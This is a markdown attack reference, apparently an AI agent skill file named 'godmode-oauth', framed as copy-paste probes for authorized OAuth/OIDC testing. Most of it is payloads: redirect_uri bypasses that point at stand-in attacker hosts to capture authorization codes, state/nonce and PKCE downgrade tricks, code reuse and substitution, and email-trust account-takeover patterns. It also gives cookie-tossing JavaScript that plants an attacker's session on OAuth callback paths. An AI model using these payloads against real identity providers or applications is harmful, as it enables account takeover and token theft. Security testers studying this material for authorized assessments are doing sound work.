# OAuth 2.0 / OIDC Attack Arsenal — `godmode-oauth`

Copy-paste probe/attack set for authorized SSO testing. `SKILL.md` carries the curated subset and methodology. Account-takeover PoCs use two test accounts you control — never a real user. `oast` = your collaborator host; `client.example.com` = the registered client; `/callback` = its registered redirect.

---

## 1. redirect_uri bypass matrix

Registered value assumed: `https://client.example.com/callback`. Fire each; the finding is the IdP (or client) issuing a `code`/token to a URL you can read.

```text
# --- Path handling (prefix / normalization / append) ---
https://client.example.com/callback/../../attacker
https://client.example.com/callback/..%2f..%2fattacker
https://client.example.com/callback/anything                 # startswith/prefix flaw
https://client.example.com/callback/%2e%2e/attacker
https://client.example.com/callback%2f@attacker.oast
https://client.example.com/callback?x=https://attacker.oast  # query append + open redirect
https://client.example.com/callback#@attacker.oast
https://client.example.com/callback\@attacker.oast           # backslash normalization
https://client.example.com/callback.attacker.oast

# --- Host handling ---
https://client.example.com.attacker.oast/callback            # suffix match flaw
https://client.example.com@attacker.oast/callback            # userinfo
https://attacker.oast/callback                               # no validation at all
https://attacker.oast#@client.example.com/callback           # fragment confusion
https://attacker.oast%2f%2eclient.example.com/callback
https://sub.client.example.com/callback                      # wildcard-subdomain abuse
https://client.example.com%00.attacker.oast/callback         # null byte
https://client.example.com%252f.attacker.oast/callback       # double-encode
https://clientXexample.com/callback                          # regex dot-not-escaped (X = any char)
//attacker.oast/callback                                     # scheme-relative
https:/client.example.com/callback                           # missing slash normalization
https:attacker.oast                                          # scheme-only

# --- localhost / native-app registrations (RFC 8252 allows variable port) ---
http://localhost:1337/callback   http://127.0.0.1:1337   http://[::1]   http://localhost@attacker.oast

# --- parameter pollution (two redirect_uri params; IdP vs validator pick differently) ---
?redirect_uri=https://client.example.com/callback&redirect_uri=https://attacker.oast
?redirect_uri=https://attacker.oast&redirect_uri=https://client.example.com/callback
```

If the host is locked, pivot to an **open redirect on the registered domain** and chain it so the code lands on the trusted callback, then forwards to you (URL or `Referer`).

## 2. Code / token leakage channels

```text
# Referer leak: callback page loads attacker/3rd-party content -> full URL (?code / #token) leaks in Referer.
# response_mode=fragment (implicit) -> token in URL fragment -> history, JS, Referer.
# response_mode=form_post downgrade: force response_mode=query/fragment where the server allows it.
# Open redirect post-callback forwards code in Location.
# Browser history / proxy logs / shared links carry codes in the query string.
# window.name / postMessage leaks on the landing page.
```

## 3. state / nonce attacks

```text
# Remove state entirely:        /authorize?...&state=            (accepted = no CSRF binding)
# Reuse a fixed/guessable state: replay another session's callback.
# Omit state on the return leg only.
# nonce (OIDC): remove it, reuse it, or send a value you control -> id_token replay/injection.
```
ATO patterns:
```text
# Login CSRF / forced login: attacker captures own callback (code + attacker account),
#   delivers to victim's browser -> victim silently in ATTACKER's account (then types data attacker reads).
# Account-linking takeover: attacker triggers "link my social", delivers callback to victim's
#   authenticated session -> attacker's identity linked to victim account -> permanent login.
```

## 4. Token-exchange attacks

```text
# PKCE downgrade: authorize WITHOUT code_challenge, redeem WITH (or without) code_verifier.
#   Token issued -> stolen codes are usable (RFC 9700 4.8 binding not enforced).
# Code reuse: redeem a code twice. Second success -> not single-use.
# Code substitution / injection: inject victim's code into your own session's token request.
# Cross-client code use: redeem a code issued for client A at client B's token endpoint.
# client_secret in the browser/mobile bundle -> confidential-client impersonation.
# Authorization code expiry: use an old code; long window = larger theft value.
# mix-up attack: two IdPs; send code from IdP-A to the client expecting IdP-B (check iss handling).
```

## 5. OIDC id_token checks (treat as JWT -> godmode-jwt, then OIDC-specifics)

```text
iss   — client checks issuer? (token from attacker IdP accepted)
aud   — token aud == this client_id? (token minted for another client replayed here)
exp/iat/nbf — expiry enforced?
nonce — matches the value the client sent?
signature/alg — RS256->HS256, alg:none, jku/kid injection (godmode-jwt)
azp   — authorized party checked when multiple audiences allowed?
at_hash / c_hash — access-token/code binding validated?
```

## 6. "Sign in with X" / email-trust abuse

```text
# Unverified email at IdP: register victim@target at an IdP WITHOUT verifying; if client trusts
#   the email claim without email_verified -> land in victim's account.
# Pre-account-takeover: create local account with victim's email first; victim's later social login merges in.
# Provider confusion: link via a weaker IdP that doesn't verify email.
# Email alias collisions: victim+x@gmail, VICTIM@target, dotted gmail -> same account resolution.
```

## 7. Cookie-tossing / session-fixation against the OAuth flow

```text
# Needs JS or cookie-setting control on any subdomain (XSS, user-hosted workspace/pages).
# From that subdomain, toss YOUR session cookie onto the parent domain with a more specific Path so
#   the browser sends it first on the OAuth endpoints only (Snyk, Elliot Ward, 2024-11-26):
document.cookie="<session_cookie>=<ATTACKER_SESSION>; Domain=.target.com; Path=/auth/<idp>/callback; Secure"
document.cookie="<session_cookie>=<ATTACKER_SESSION>; Domain=.target.com; Path=/api/authorize; Secure"
# Victim stays logged in elsewhere, but their "Connect <IdP>" completes under your session ->
#   their provider identity is linked to YOUR account (GitPod, CVE-2024-21583). Fix: __Host- cookies.
# Prove with two test accounts. See godmode-session-attacks for cookie-prefix and tossing details.
```

## 8. Scope / consent abuse

```text
# scope escalation: add scopes the UI didn't request (&scope=openid email admin offline_access).
# Silent re-consent: prompt=none to reuse an existing grant for broadened scope.
# refresh_token theft/replay: long-lived, not rotated, usable after logout.
# Device-code flow: phish the user_code; poll token endpoint for the victim's approval.
```

## 9. Burp workflow quick commands

```text
# Burp "OAuth" / request-tampering: intercept /authorize, mutate redirect_uri from the matrix (§1).
# Collaborator as attacker redirect host to catch leaked code/token.
# Pull /.well-known/openid-configuration -> authorization_endpoint, token_endpoint, jwks_uri,
#   response_types_supported, grant_types_supported, code_challenge_methods_supported.
curl -s https://idp/.well-known/openid-configuration | jq '{authorization_endpoint,token_endpoint,jwks_uri,response_types_supported,code_challenge_methods_supported}'
```
